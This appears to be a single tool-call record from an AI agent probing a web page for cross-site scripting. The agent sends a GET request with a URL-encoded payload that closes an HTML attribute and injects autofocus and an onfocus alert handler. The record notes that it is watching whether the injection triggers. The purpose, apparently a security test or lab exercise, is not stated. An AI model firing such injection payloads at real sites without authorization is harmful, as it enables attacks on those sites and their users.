# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察autofocus+onfocus闭合属性注入是否触发success","directly_call_identifier":"xss_test_autofocus_onfocus","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=%22+autofocus+onfocus%3Dalert%28%27XSS%27%29%2F%2F","timeout":10},"identifier":"xss_test_autofocus_onfocus"}
```

